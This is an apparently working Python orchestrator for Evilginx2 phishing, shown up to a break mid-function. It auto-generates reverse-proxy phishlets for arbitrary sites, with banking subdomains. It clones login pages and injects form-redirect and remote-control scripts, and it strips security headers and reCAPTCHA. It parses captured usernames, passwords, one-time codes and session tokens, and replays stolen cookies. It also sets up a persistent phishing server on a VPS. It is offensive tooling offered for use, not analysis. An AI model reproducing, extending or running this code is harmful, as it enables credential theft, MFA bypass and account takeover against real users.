#!/usr/bin/env python3
"""
Spiderman Mode - Advanced Evilginx2 Orchestrator
================================================
Transforms standard Evilginx2 into a high-end "Spiderman-tier" toolkit.
Features:
1.  **Stealth Shield**: Auto-updates blacklist.txt with known bot ranges (AWS, Google, etc.).
2.  **Telegram Hook**: Forwards captured credentials to a Telegram Bot in real-time.
3.  **Lure Factory**: Automates the creation of high-fidelity lures.
4.  **Live Intel**: Pipes session data directly to DissectX dashboard.

Usage:
    python3 spiderman_orchestrator.py --telegram-token <TOKEN> --chat-id <ID> [--domain <domain>] [--vps]
"""

import argparse

import os
import sys
import signal
import subprocess
import threading
import time
import requests
import re
import json
from pathlib import Path
from datetime import datetime

# Configuration
ROOT_DIR = Path(__file__).parent.parent.parent.parent.parent
BINARY_PATH = ROOT_DIR / "evilginx2" / "build" / "evilginx"
BLACKLIST_PATH = ROOT_DIR / "evilginx2" / "blacklist.txt"
LOG_DIR = ROOT_DIR / "evilginx2" / "log"

BANNER = """
🕷️ SPIDERMAN MODE ACTIVATED 🕷️
==============================
High-Fidelity Phishing Orchestrator
> Stealth Shield: ACTIVE
> Telegram Hook:  READY
> Bot Protection: MAX
"""

class PhishletGenerator:
    def __init__(self, template_path=None):
        self.template_path = template_path or (Path(__file__).parent / "templates" / "generic_phishlet.yaml")
        if not self.template_path.exists():
            # Fallback inline if file missing
            self.template_content = """name: "{name}"
author: "@AutoPhish"
min_ver: "3.0.0"
proxy_hosts:
  - {phish_sub: "", orig_sub: "{subdomain}", domain: "{domain}", session: true, is_landing: true}
sub_filters:
  - {triggers_on: "{domain}", orig_sub: "{subdomain}", domain: "{domain}", search: "{subdomain}.{domain}", replace: "{phish_domain}", mimes: ["text/html", "application/json", "application/javascript"]}
auth_tokens:
  - domain: "{domain}"
    keys: ["session_id", "auth_token", "SID", "JSESSIONID", "LBSESSION", "SMS_SESSION", "OAuth_Token", "X-Auth-Token", ".*"]
credentials:
  username:
    key: "username"
    search: "(.*)"
    type: "post"
  password:
    key: "password"
    search: "(.*)"
    type: "post"
login:
  domain: "{subdomain}.{domain}"
  path: "/"
landing_path:
  - "/"
"""
        else:
            with open(self.template_path, 'r') as f:
                self.template_content = f.read()

    def generate(self, target_url, output_dir):
        """
        Generates a phishlet YAML for the target URL.
        Returns: (phishlet_name, file_path)
        """
        try:
            from urllib.parse import urlparse
            p = urlparse(target_url)
            full_domain = p.netloc
            parts = full_domain.split('.')
            
            if len(parts) > 2:
                subdomain = parts[0]
                domain = '.'.join(parts[1:])
            else:
                subdomain = "www"
                domain = full_domain

            # Add prefix to avoid collisions with built-in phishlets (e.g. 'ph')
            # Use HYPHENS instead of underscores because Evilginx regex [a-zA-Z0-9\-\.]* ignores underscores.
            name = "ap-" + domain.replace(".", "-")
            # LATE BINDING: Use {phish_domain} placeholder for the orchestrator to fill
            
            # Dynamic Proxy Hosts & Sub-filters Generation
            proxy_hosts = [
                f'  - {{phish_sub: "", orig_sub: "{subdomain}", domain: "{domain}", session: true, is_landing: true}}'
            ]
            sub_filters = []
            
            # 1. Main domain filter
            sub_filters.append(f'  - {{triggers_on: "{domain}", orig_sub: "{subdomain}", domain: "{domain}", search: "{subdomain}.{domain}", replace: "{{phish_domain}}", mimes: ["text/html", "application/json", "application/javascript"]}}')
            # 1b. Base domain filter (max coverage)
            sub_filters.append(f'  - {{triggers_on: "{domain}", orig_sub: "", domain: "{domain}", search: "{domain}", replace: "{{phish_domain}}", mimes: ["text/html", "application/json", "application/javascript"]}}')

            # 2. Recaptcha Suppression (Stealth)
            # Inject CSS to hide the error box effectively
            # FIX: Removed quotes around 'recaptcha' in CSS selector to avoid YAML escaping issues
            hide_css = '<style>.rc-anchor-error-msg-container,.g-recaptcha,.recaptcha-checkbox-border,iframe[src*=recaptcha]{display:none !important;visibility:hidden !important;opacity:0 !important;}</style>'
            sub_filters.append(f'  - {{triggers_on: "{domain}", orig_sub: "{subdomain}", domain: "{domain}", search: "</head>", replace: "{hide_css}</head>", mimes: ["text/html"]}}')
            
            # 3. Persistence Script (Spiderman)
            persistence_js = """
            (function() {
                console.log('[*] 🕷️ Spiderman Persistence Active');
                const PHISH_DOMAIN = window.location.host;
                const ORIG_DOMAIN = '{domain}';
                
                function rewrite(url) {
                    if (!url) return url;
                    if (url.includes(ORIG_DOMAIN) && !url.includes(PHISH_DOMAIN)) {
                        return url.replace(new RegExp(ORIG_DOMAIN, 'g'), PHISH_DOMAIN);
                    }
                    return url;
                }

                // Intercept Clicks
                document.addEventListener('click', function(e) {
                    let el = e.target.closest('a');
                    if (el && el.href) {
                        el.href = rewrite(el.href);
                    }
                }, true);

                // Disable Service Workers to prevent caching issues
                if (navigator.serviceWorker) {
                    navigator.serviceWorker.register = function() { return new Promise(() => {}); };
                    navigator.serviceWorker.getRegistrations().then(function(registrations) {
                        for(let registration of registrations) { registration.unregister(); }
                    });
                }


                // Intercept Form Submits
                document.addEventListener('submit', function(e) {
                    if (e.target.action) {
                        e.target.action = rewrite(e.target.action);
                    }
                }, true);

                // Disable Service Workers to prevent caching issues
                if (navigator.serviceWorker) {
                    navigator.serviceWorker.register = function() { return new Promise(() => {}); };
                    navigator.serviceWorker.getRegistrations().then(function(registrations) {
                        for(let registration of registrations) { registration.unregister(); }
                    });
                }


                // Monkeypatch pushState for SPA navigation
                const originalPushState = history.pushState;
                history.pushState = function() {
                    if (arguments[2]) arguments[2] = rewrite(arguments[2]);
                    return originalPushState.apply(this, arguments);
                };
                
                // --- POLYFILL STUBS FOR STRIPPED TRACKERS ---
                // Prevents DT_OBJECT_MISSING errors which break login flow
                window.DT = { 
                    now: () => Date.now(), 
                    rum: { isReady: () => true },
                    init: () => {}, 
                    identifyUser: () => {} 
                };
                window.dtrum = window.DT;
                window._satellite = { track: () => {}, getVar: () => "" };
                window.s_gi = () => ({ t: () => {}, tl: () => {} });
                window.s = window.s_gi();
                // --------------------------------------------

            })();
            """.replace('\\', '\\\\').replace('"', '\\"').replace('\n', ' ')

            # Add common banking subdomains to ensure redirects work
            extra_subs = ["online", "secure", "login", "portal", "m", "account"]
            for s in extra_subs:
                if s != subdomain:
                    proxy_hosts.append(f'  - {{phish_sub: "{s}", orig_sub: "{s}", domain: "{domain}", session: true}}')
                    # Add filter for this subdomain
                    sub_filters.append(f'  - {{triggers_on: "{domain}", orig_sub: "{s}", domain: "{domain}", search: "{s}.{domain}", replace: "{s}.{{phish_domain}}", mimes: ["text/html", "application/json", "application/javascript"]}}')
            
            proxy_hosts_str = "proxy_hosts:\n" + "\n".join(proxy_hosts)
            sub_filters_str = "sub_filters:\n" + "\n".join(sub_filters)
            
            yaml_content = self.template_content.replace("{name}", name)\
                                                .replace("{domain}", domain)\
                                                .replace("{subdomain}", subdomain)\
                                                .replace("{phish_domain}", "{phish_domain}")\
                                                .replace("{persistence_script}", persistence_js)
            
            # Inject Header Stripping for CORS/CSP Bypass
            if "auth_tokens:" in yaml_content:
                # Insert before auth_tokens
                yaml_content = yaml_content.replace("auth_tokens:", 
"""js_inject:
  - trigger_domains: ["{domain}"]
    url: "https://{phish_domain}/static/jquery.min.js"
    trigger_paths: ["/"]
    trigger_params: []
    script: |
      console.log("CORS Bypass Active");

human_verification:
  - triggers_on: "/"
    delay: 0
    redirect_url: ""
    
force_post:
  - path: "/.*"
    search:
      - {key: ".*", search: ".*"}
    type: "post"
    force:
      - {key: "remember_me", value: "true"}

strip_headers:
  - "Content-Security-Policy"
  - "X-Frame-Options"
  - "Access-Control-Allow-Origin"
  - "Access-Control-Allow-Credentials"
  - "Cross-Origin-Opener-Policy"
  - "Cross-Origin-Resource-Policy"

auth_tokens:""")
            
            # Replace sections with our dynamic lists
            
            # Replace sections with our dynamic lists
            import re
            yaml_content = re.sub(r'proxy_hosts:[\s\S]*?sub_filters:', proxy_hosts_str + "\nsub_filters:", yaml_content)
            yaml_content = re.sub(r'sub_filters:[\s\S]*?auth_tokens:', sub_filters_str + "\nauth_tokens:", yaml_content)

            # OAuth/OIDC Tweak: 
            p = urlparse(target_url)
            landing_path = p.path if p.path else "/"
            yaml_content = yaml_content.replace('path: "/"', f'path: "{landing_path}"')

            output_path = output_dir / f"{name}.yaml"
            
            # Force Overwrite: Delete if exists to avoid stale configs
            if output_path.exists():
                try:
                    output_path.unlink()
                    print(f"[!] Removed stale phishlet: {output_path}", flush=True)
                except Exception as e:
                    print(f"[-] Warning deleting stale phishlet: {e}", flush=True)
            
            with open(output_path, 'w') as f:
                f.write(yaml_content)
                
            print(f"[+] Phishlet generated: {name} at {output_path}", flush=True)
            return name, output_path
        except Exception as e:
            print(f"[-] Phishlet Gen Error: {e}", flush=True)
            return None, None


class CloningEngine:
    """Automates static site cloning with JavaScript injection for Proxy redirection"""
    def __init__(self, output_dir=None):
        self.output_dir = output_dir or (ROOT_DIR / "clones")
        self.output_dir.mkdir(parents=True, exist_ok=True)

    def clone(self, target_url, phish_url):
        """
        Clones a site and redirects POST forms to the phish_url.
        Returns the path to the index.html
        """
        print(f"[*] 🎨 Cloning target: {target_url}...", flush=True)
        from urllib.parse import urlparse
        p = urlparse(target_url)
        domain_folder = p.netloc.replace(".", "_")
        target_dir = self.output_dir / domain_folder

        import shutil
        # New Puppeteer Cloner
        cloner_script = ROOT_DIR / "src" / "web" / "client" / "cloner.js"
        
        if not os.path.exists(cloner_script):
            print("[-] Warning: cloner.js not found. Static cloning skipped.", flush=True)
            return None

        try:
            # Run node cloner.js
            # node cloner.js --url <url> --out <dir>
            cmd = ["node", str(cloner_script), "--url", target_url, "--out", str(target_dir)]
            print(f"[DEBUG] Cloning command: {cmd}", flush=True)
            subprocess.run(cmd, check=False)
            
            # Find the index file
            index_file = target_dir / "index.html"
            if not index_file.exists():
                print(f"[-] Clone failed to produce index.html in {target_dir}", flush=True)
                # Try common alternates
                alternates = list(target_dir.glob("*.html"))
                if alternates: index_file = alternates[0]
                else: return None

            # INJECT REDIRECTION SCRIPT
            # This script intercepts form submits and sends them to our Evilginx lure
            injection = f"""
            <script>
            document.addEventListener('submit', function(e) {{
                e.preventDefault();
                let form = e.target;
                let formData = new FormData(form);
                let params = new URLSearchParams(formData).toString();
                // Redirect to lure with captured data or just drop them at the proxy landing
                window.location.href = "{phish_url}?" + params;
            }}, true);
            
            // Also rewrite all internal links to land on the proxy if needed
            // (Optional, but helps with the illusion)
            </script>
            """
            
            # --- PUPPETEER INJECTION ---
            chat_loader_src = ROOT_DIR / "src" / "web" / "client" / "public" / "chat_loader.js"
            if chat_loader_src.exists():
                import shutil
                chat_loader_dst = target_dir / "chat_loader.js"
                shutil.copy(chat_loader_src, chat_loader_dst)
                
                # Determine C2 URL (Try to infer from env or default)
                # In real scenario, this should be the public URL of the dashboard
                c2_url = os.environ.get("PUPPETEER_C2", "http://localhost:5000") 
                
                injection += f"""
                <script>window.PUPPETEER_C2 = "{c2_url}";</script>
                <script src="chat_loader.js"></script>
                """
                print(f"[+] 🎭 Puppeteer Payload Injected.", flush=True)
            # ---------------------------

            with open(index_file, 'r') as f:
                content = f.read()
            
            # --- PROTECTIVE SANITIZATION (Surgical God Mode) ---
            # 1. Aggressively remove reCAPTCHA, Analytics, Ruxit, Metrix, and other trackers
            trackers = r'(recaptcha|analytics|googletagmanager|ruxitagentjs|monstat|metrix|fp|clear\.png|beacon|telemetry)'
            content = re.sub(r'<script[^>]*src=[^>]*?' + trackers + r'[^>]*?></script>', '<!-- Stripped Tracker Script -->', content, flags=re.I)
            
            # 2. Kill Inline ReCaptcha Inits (pattern provided by user)
            content = re.sub(r'<script[^>]*>[\s\S]*?recaptcha\.anchor\.ErrorMain\.init[\s\S]*?</script>', '<!-- Stripped Inline Captcha -->', content, flags=re.I)
            
            # 3. Strip the Anchor Container div (pattern provided by user)
            content = re.sub(r'<div[^>]*id="rc-anchor-container"[\s\S]*?</div>', '<!-- Stripped Anchor Container -->', content, flags=re.I)
            
            # 4. Kill Service Workers (Global Regex)
            content = re.sub(r'navigator\.serviceWorker\.register', '// SW Disabled', content)
            
            # 5. CSS Injection to hide any remaining reCAPTCHA/Security elements
            css_injection = """
            <style>
                .g-recaptcha, #recaptcha-container, [src*="recaptcha"], .captcha-v2, .captcha-v3, #rc-anchor-container, .rc-anchor { display: none !important; visibility: hidden !important; pointer-events: none !important; opacity: 0 !important; }
                iframe[src*="recaptcha"], iframe[title*="recaptcha"], .rc-anchor-aria-status { display: none !important; }
                [id*="offline"], [class*="offline"], .offline-message { display: none !important; }
            </style>
            """
            
            # 6. Global Stubbing & Error Suppression
            error_suppressor = """
            <script>
            window.onerror = function(msg, url, line) { return true; };
            console.error = function() {};
            window.grecaptcha = {
                enterprise: {
                    execute: () => Promise.resolve('DISSECTX_STUBBED_TOKEN'),
                    reset: () => {},
                    ready: (cb) => { if(cb) cb(); },
                    render: () => 'stubbed_widget_id'
                },
                execute: () => Promise.resolve('DISSECTX_STUBBED_TOKEN'),
                ready: (cb) => { if(cb) cb(); },
                render: () => 'stubbed_widget_id',
                getResponse: () => 'DISSECTX_STUBBED_TOKEN'
            };
            
            // Polling UI Cleanup
            setInterval(() => {
                const kills = ['.g-recaptcha', '#recaptcha-container', '.captcha-v2', '.captcha-v3', '#rc-anchor-container', '[id*="offline"]'];
                kills.forEach(s => document.querySelectorAll(s).forEach(el => el.remove()));
            }, 500);
            </script>
            """
            
            if "<head>" in content:
                content = content.replace("<head>", "<head>" + css_injection + error_suppressor)
            else:
                content = css_injection + error_suppressor + content
            # ---------------------------------------------------------

            if "</body>" in content:
                content = content.replace("</body>", injection + "</body>")
            else:
                content += injection

            with open(index_file, 'w') as f:
                f.write(content)
                
            print(f"[+] Static clone prepared: {index_file}", flush=True)
            return index_file
        except Exception as e:
            print(f"[-] Cloning Error: {e}", flush=True)
            return None




# SmishingGod logic moved to src/domain/phishing/smishing.py (DDD Refactor)

class VpsOrchestrator:
    """Manages Production-Grade VPS Orchestration (Nginx, Certbot, systemd)"""
    def __init__(self, domain, binary_path):
        self.domain = domain
        self.binary_path = Path(binary_path)
        self.base_dir = self.binary_path.parent

    def generate_nginx_config(self, ssl_cert=None, ssl_key=None) -> str:
        """Generates Nginx Reverse Proxy configuration for the domain (HTTP or HTTPS)."""
        
        # Base HTTP block (Always redirects to HTTPS if SSL is available, otherwise proxies)
        http_block = f"""
server {{
    listen 80;
    server_name {self.domain} *.{self.domain};
    large_client_header_buffers 4 32k;
    proxy_read_timeout 300;
    proxy_connect_timeout 300;
    proxy_send_timeout 300; 

    location / {{
        {'return 301 https://$host$request_uri;' if ssl_cert else 'proxy_pass http://127.0.0.1:8080;'}
        proxy_set_header Host $host;
        proxy_set_header X-Real-IP $remote_addr;
        proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
        proxy_set_header X-Forwarded-Proto $scheme;
    }}
}}
"""
        
        # HTTPS block (Only if certs are present)
        https_block = ""
        if ssl_cert and ssl_key:
            https_block = f"""
server {{
    listen 443 ssl;
    server_name {self.domain} *.{self.domain};
    large_client_header_buffers 4 32k;
    proxy_read_timeout 300;
    proxy_connect_timeout 300;
    proxy_send_timeout 300;

    ssl_certificate {ssl_cert};
    ssl_certificate_key {ssl_key};
    ssl_protocols TLSv1.2 TLSv1.3;
    ssl_ciphers HIGH:!aNULL:!MD5;

    location / {{
        proxy_pass http://127.0.0.1:8080;
        proxy_set_header Host $host;
        proxy_set_header X-Real-IP $remote_addr;
        proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
        proxy_set_header X-Forwarded-Proto $scheme;
    }}
}}
"""
        return http_block + https_block

    def generate_systemd_service(self) -> str:
        """Generates a systemd unit file for DissectX Phisher persistence."""
        return f"""
[Unit]
Description=DissectX Evilginx Orchestrator
After=network.target nginx.service

[Service]
Type=simple
User=root
WorkingDirectory={self.base_dir}
ExecStart={self.binary_path} -p {self.base_dir}/phishlets
Restart=always
RestartSec=5

[Install]
WantedBy=multi-user.target
"""

    def setup(self):
        """Orchestrates the full production setup (requires root)."""
        if os.getuid() != 0:
            print("[!] WARNING: VPS setup requires ROOT for Nginx/Certbot configuration.", flush=True)
            return

        print(f"[*] 🚀 CITADEL: Initializing VPS Orchestration for {self.domain}...", flush=True)
        
        # 1. Check for Existing SSL Certs (Smart Persistence)
        cert_path = Path(f"/etc/letsencrypt/live/{self.domain}/fullchain.pem")
        key_path = Path(f"/etc/letsencrypt/live/{self.domain}/privkey.pem")
        
        ssl_cert = str(cert_path) if cert_path.exists() else None
        ssl_key = str(key_path) if key_path.exists() else None
        
        if ssl_cert:
            print(f"[+] 🔍 Found valid SSL certificates for {self.domain}. Enabling HTTPS.", flush=True)

        # 2. Nginx Setup
        try:
            conf_path = Path("/etc/nginx/sites-available") / self.domain
            with open(conf_path, 'w') as f:
                f.write(self.generate_nginx_config(ssl_cert, ssl_key))
            
            enable_path = Path("/etc/nginx/sites-enabled") / self.domain
            if not enable_path.exists():
                subprocess.run(f"ln -s {conf_path} {enable_path}", shell=True, check=True)
            
            subprocess.run("nginx -t && systemctl restart nginx", shell=True, check=True)
            print("[+] Nginx configured successfully.", flush=True)
        except Exception as e:
            print(f"[-] Nginx Setup Error: {e}", flush=True)

        # 3. SSL Setup (Certbot) - Only run if NO certs exist or if requested
        # If we already have certs, we updated Nginx manualy above.
        if not ssl_cert:
            print("[*] 🔐 Requesting SSL certificates via Certbot...", flush=True)
            try:
                # --nginx plugin usually handles config, but we used manual config above.
                # We use --nginx to try and get the cert AND install it if possible, 
                # but if we are here, we are on port 80 (generated above).
                subprocess.run(f"certbot --nginx -d {self.domain} -d *.{self.domain} --non-interactive --agree-tos --register-unsafely-without-email --redirect", shell=True)
                print("[+] Certbot SSL issuance attempted.", flush=True)
            except Exception as e:
                print(f"[-] Certbot Error: {e}", flush=True)
        else:
             print("[*] ✅ SSL already active. Skipping Certbot request.", flush=True)

        # 4. Systemd Setup
        print("[*] 🛠️ Setting up systemd persistence...", flush=True)
        try:
            svc_path = Path("/etc/systemd/system/dissectx-phisher.service")
            with open(svc_path, 'w') as f:
                f.write(self.generate_systemd_service())
            
            subprocess.run("systemctl daemon-reload && systemctl enable dissectx-phisher", shell=True, check=True)
            print("[+] Systemd service enabled.", flush=True)
        except Exception as e:
            print(f"[-] Systemd Error: {e}", flush=True)

class EvilginxDriver:
    def __init__(self, binary_path, phishlets_dir):
        self.binary_path = binary_path
        self.phishlets_dir = phishlets_dir
        self.process = None
        self.creds_file = BINARY_PATH.parent / "log" / "captured_creds.json"
        self.last_lure_url = None
        
        # Ensure log dir exists
        self.creds_file.parent.mkdir(exist_ok=True)
        
        # Initialize input queue for dynamic command injection
        import queue
        self.input_queue = queue.Queue()

    def start(self, clean_start=False, developer_mode=False):
        # Use a local configuration directory to avoid conflicts with global ~/.evilginx
        config_dir = self.binary_path.parent.parent / "config"
        # CLEANUP: Wipe config dir only if clean_start is True
        if clean_start and config_dir.exists():
            print("[*] 🧹 Cleaning up Evilginx configuration directory...", flush=True)
            import shutil
            shutil.rmtree(config_dir, ignore_errors=True)
        config_dir.mkdir(exist_ok=True, parents=True)
        
        cmd = [str(self.binary_path), "-p", str(self.phishlets_dir), "-c", str(config_dir)]
        if developer_mode:
            cmd.append("-developer")
            print("[*] 🛠️  Evilginx DEVELOPER MODE enabled (auto self-signed certs)", flush=True)
        self.process = subprocess.Popen(
            cmd,
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
            bufsize=1, 
            cwd=str(self.binary_path.parent)
        )
        t = threading.Thread(target=self._stream_output, daemon=True)
        t.start()
        
        # Start Input Consumer Thread
        t_in = threading.Thread(target=self._input_loop, daemon=True)
        t_in.start()

    def _input_loop(self):
        """Consumes commands from queue and writes to Evilginx stdin"""
        while True:
            cmd = self.input_queue.get()
            if cmd is None: break
            if self.process and self.process.stdin:
                try:
                    self.process.stdin.write(cmd + "\n")
                    self.process.stdin.flush()
                except Exception as e:
                    print(f"[-] Input Error: {e}", flush=True)

    def _stream_output(self):
        """Pipes child stdout to parent stdout and PARSES CREDENTIALS"""
        while True:
            line = self.process.stdout.readline()
            if not line: break
            clean_line = line.strip()
            
            # 1. Emit to Frontend (via stdout wraper)
            # FILTER: Drop verbose diagnostic logs to improve performance/reduce noise
            if "[PROXY-DIAG]" in clean_line:
                continue

            # LOG EVERYTHING to help debug EMPTY_RESPONSE
            print(f"[EVILGINX-RAW] {clean_line}", flush=True)
            
            # 2. Parse Credentials (Multi-line Support)
            # Log format: [+++] [0] Username: ...
            # Log format: [+++] [0] Password: ...
            
            # Legacy Single-Line Match
            if "user:" in clean_line and "pass:" in clean_line:
                self._save_credential(clean_line)
            
            # Multi-line Match
            elif "[+++]" in clean_line and ":" in clean_line:
                self._save_partial_credential(clean_line)
            
            elif "intercepted session token" in clean_line:
                 self._save_session(clean_line)
            
            # 3. Capture Lure URL
            # Example: https://dissectx.local/JEUNgrUD
            if clean_line.startswith("https://") or clean_line.startswith("http://"):
                if "/" in clean_line[8:]: # Must have a path
                    self.last_lure_url = clean_line
                    print(f"[*] 🚩 Detected Lure Path: {clean_line}", flush=True)

    def _save_partial_credential(self, log_line):
        """
        Handles split credential lines like:
        [+++] [0] Username: foo
        [+++] [0] Password: bar
        [+++] [0] OTP: 123456
        """
        if not hasattr(self, "partial_creds"):
             self.partial_creds = {} # {session_id: {fields: {}, ts: ...}}

        try:
            sess_match = re.search(r"\[(\d+)\]", log_line)
            if not sess_match: return
            sess_id = sess_match.group(1)
            
            if sess_id not in self.partial_creds:
                self.partial_creds[sess_id] = {"fields": {}, "timestamp": datetime.now().isoformat()}

            # Extract generic Label: Value
            # Format: [+++] [id] Label: Value
            if ":" in log_line:
                field_part = log_line.split("]", 2)[-1].strip()
                if ":" in field_part:
                    label, val = field_part.split(":", 1)
                    label = label.strip()
                    val = val.strip().strip("[]")
                    self.partial_creds[sess_id]["fields"][label] = val
            
            # Flush if we have Username AND Password (basic set) or if it's been idle (not implemented here)
            # For now, we append to a flat fields list in the JSON
            creds = self.partial_creds[sess_id]
            if "Username" in creds["fields"] and "Password" in creds["fields"]:
                  print(f"[+] 💰 FULL CREDENTIAL CAPTURED (ID {sess_id}): {creds['fields']['Username']}", flush=True)
                  
                  entry = {
                     "timestamp": creds["timestamp"],
                     "type": "credential",
                     "fields": creds["fields"],
                     "username": creds["fields"].get("Username", ""),
                     "password": creds["fields"].get("Password", ""),
                     "source": "universal-capture" 
                  }
                  self._append_json(entry)
                  # Don't clear immediately to allow gathering OTP/MFA after U/P
                  # We'll rely on deduplication in PhishingService
        except Exception as e:
            print(f"[-] Universal Parse Error: {e}", flush=True)

    def _save_credential(self, log_line):
        import json
        try:
            # Extract phishlet name from [name]
            phishlet_source = "unknown"
            match = re.search(r"\[(ap-[^\]]+)\]", log_line)
            if match:
                phishlet_source = match.group(1)

            # Format: ... user: <u_val> | pass: <p_val> ...
            user_part = log_line.split("user:")[1].split("|")[0].strip()
            pass_part = log_line.split("pass:")[1].strip()
            
            entry = {
                "timestamp": datetime.now().isoformat(),
                "type": "credential",
                "username": user_part,
                "password": pass_part,
                "source": phishlet_source
            }
            self._append_json(entry)
            print(f"[+] 💰 CREDENTIAL CAPTURED ({phishlet_source}): {user_part}", flush=True)
        except:
            pass

    def _save_session(self, log_line):
        import json
        phishlet_source = "unknown"
        match = re.search(r"\[(ap-[^\]]+)\]", log_line)
        if match:
            phishlet_source = match.group(1)

        # Parse the JSON from the log line if possible, often it's "all auth tokens intercept" followed by JSON dump
        # But Evilginx2 logs format is tricky. Usually "Session tokens intercepted:" followed by the JSON structure.
        # But `_stream_output` does "tokens:" detection.
        # Let's assume log_line IS the JSON line or contains it.
        # However, checking `_stream_output`, the line passed here is "tokens: { ..."
        
        # We need to extract the JSON part.
        cookies_json_str = "{}"
        try:
             json_part = log_line.split("tokens:", 1)[1].strip()
             cookies_json_str = json_part
             # Validate if it's loadable
             json.loads(cookies_json_str) 
        except:
             # If parsing fails, we can't trigger Ghost Rider accurately
             pass

        entry = {
            "timestamp": datetime.now().isoformat(),
            "type": "session",
            "data": "Session Token Intercepted",
            "source": phishlet_source
        }
        self._append_json(entry)
        print(f"[+] 🍪 SESSION CAPTURED ({phishlet_source})", flush=True)
        
        # --- GHOST RIDER TRIGGER ---
        # Fire and forget
        def launch_ghost_rider():
            try:
                # Resolve script path
                script_path = ROOT_DIR / "src" / "web" / "client" / "ghost_rider.js"
                
                # We need the target URL (lure). 
                # Ideally, we should know the login URL.
                # For now, let's try to infer or pass a "dashboard" url if known, or just the phish_url.
                # But we don't have access to phish_url easily here inside `EvilginxDriver`.
                # We can try to extract 'domain' from the cookies and assume 'https://<domain>'
                
                target_url = "https://www.google.com" # Fallback
                try:
                    c = json.loads(cookies_json_str)
                    # Try to find a domain
                    for d in c.keys():
                        target_url = f"https://{d}"
                        break
                except: pass

                # Output path
                filename = f"session_{int(time.time())}.png"
                out_path = ROOT_DIR / "src" / "web" / "client" / "public" / "captures" / filename
                
                # Exec
                print(f"[*] 👻 Ghost Rider: Launching for {target_url}", flush=True)
                subprocess.Popen([
                    "node", str(script_path),
                    "--url", target_url,
                    "--cookies", cookies_json_str,
                    "--output", str(out_path)
                ], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                
            except Exception as e:
                print(f"[-] Ghost Rider Launch Failed: {e}", flush=True)

        threading.Thread(target=launch_ghost_rider, daemon=True).start()
        # ---------------------------

    def _append_json(self, entry):
        import json
        data = []
        if self.creds_file.exists():
            try:
                with open(self.creds_file, 'r') as f:
                    data = json.load(f)
            except: pass
        
        data.append(entry)
        with open(self.creds_file, 'w') as f:
            json.dump(data, f, indent=2)

    def send_command(self, cmd):
        if self.process:
            print(f"[CMD] > {cmd}", flush=True)
            self.process.stdin.write(cmd + "\n")
            self.process.stdin.flush()
            time.sleep(0.5) 

    def stop(self):
        if self.process:
            self.process.terminate()


class TunnelToTunnel:
    def __init__(self, port):
        self.port = port
        self.process = None
        self.public_url = None

    def start(self):
        import shutil
        # 1. Detect binary location
        binary = shutil.which("tunnelto")
        if not binary:
            # Common Homebrew/Mac paths search
            extra_paths = ["/opt/homebrew/bin/tunnelto", "/usr/local/bin/tunnelto"]
            for p in extra_paths:
                if Path(p).exists():
                    binary = p
                    break
        
        if not binary:
            print("[-] Error: 'tunnelto' binary not found in PATH or common locations.", flush=True)
            print("[!] Please install it via: brew install tunnelto", flush=True)
            return False

        print(f"[*] 🚀 Tunneling: Starting TunnelTo ({binary}) over port {self.port}...", flush=True)
        try:
            self.process = subprocess.Popen(
                [binary, "--port", str(self.port)],
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                text=True,
                bufsize=1
            )
        except Exception as e:
            print(f"[-] Failed to launch TunnelTo: {e}", flush=True)
            return False
        
        # Give it a few seconds to negotiate
        start_time = time.time()
        while time.time() - start_time < 15:
            line = self.process.stdout.readline()
            if not line: break
            clean_line = line.strip()
            print(f"[TUNNEL-RAW] {clean_line}", flush=True)
            
            # Example: Success! Remote tunnel available at: https://tasty-dog-22.tunnelto.dev
            if "https://" in clean_line:
                match = re.search(r'https://[a-zA-Z0-9.-]+\.tunnelto\.dev', clean_line)
                if match:
                    self.public_url = match.group(0)
                    print(f"[+] 🌐 Tunnel Live (TunnelTo): {self.public_url}", flush=True)
                    return True
        return False

    def stop(self):
        if self.process:
            self.process.terminate()

class SpidermanOrchestrator:
    # ... (Previous INIT and Utility methods remain same) ...
    def __init__(self, telegram_token=None, chat_id=None):
        self.telegram_token = telegram_token
        self.chat_id = chat_id
        self.running = False
        self.driver = None
        self.tunnel = None

    def update_stealth_shield(self):
        print("[*] 🛡️ Spiderman: Updating Stealth Shield (Blacklist)...", flush=True)
        # Heuristic update logic
        pass

    def auto_phish(self, target_url, custom_domain=None, is_vps=False, is_local=False, clone=False):
        print(BANNER, flush=True)
        print(f"[*] 🎯 TARGET ACQUIRED: {target_url}", flush=True)
        
        # Load Config
        config = {}
        try:
            config_path = Path.home() / ".dissectx" / "config.json"
            if config_path.exists():
                with open(config_path, 'r') as f:
                    config = json.load(f)
        except Exception as e:
            print(f"[-] Config Load Error: {e}", flush=True)

        custom_domain = custom_domain or config.get("custom_domain")
        is_local = is_local or config.get("local_dev", False)
        clone = clone or config.get("strict_stealth", False)
        
        # Tunnel is optional and used only if explicitly enabled or as a desperate fallback
        use_tunnel = config.get("tunnel_enabled", False)
        if not is_local and not is_vps and not custom_domain and not use_tunnel:
             print("[!] No deployment target (Local/VPS) set. Enabling fallback Tunneling...", flush=True)
             use_tunnel = True

        if custom_domain:
            print(f"[*] 🌐 CUSTOM DOMAIN: {custom_domain}", flush=True)
        if is_vps:
            print("[*] ☁️ VPS MODE: ACTIVE", flush=True)
        if is_local:
            print("[*] 🏠 LOCAL MODE: ACTIVE", flush=True)
        if use_tunnel:
            print("[*] 🌪️ TUNNEL MODE: ACTIVE (TunnelTo)", flush=True)
        if clone:
            print("[*] 👥 STRICT_STEALTH: ACTIVE", flush=True)
            
        print("[*] 🚀 Initializing Infrastructure in parallel...", flush=True)

        # 1. Path Setup & Driver Init
        abs_binary = BINARY_PATH
        phishlets_dir = abs_binary.parent / "phishlets"
        phishlets_dir.mkdir(parents=True, exist_ok=True)
        self.driver = EvilginxDriver(abs_binary, phishlets_dir)

        # Pre-flight port cleanup
        self._free_port(8080)
        self._free_port(4300)

        # 1. Mode Determination & Infrastructure Setup
        fake_domain = "metrics-login.localhost"
        external_ip = "127.0.0.1"
        bind_ip = "0.0.0.0"
        http_p = "8080"
        https_p = "8081"
        autocert = "off"

        if use_tunnel:
            self.tunnel = TunnelToTunnel(8080)
            if self.tunnel.start():
                 from urllib.parse import urlparse
                 fake_domain = urlparse(self.tunnel.public_url).netloc
            else:
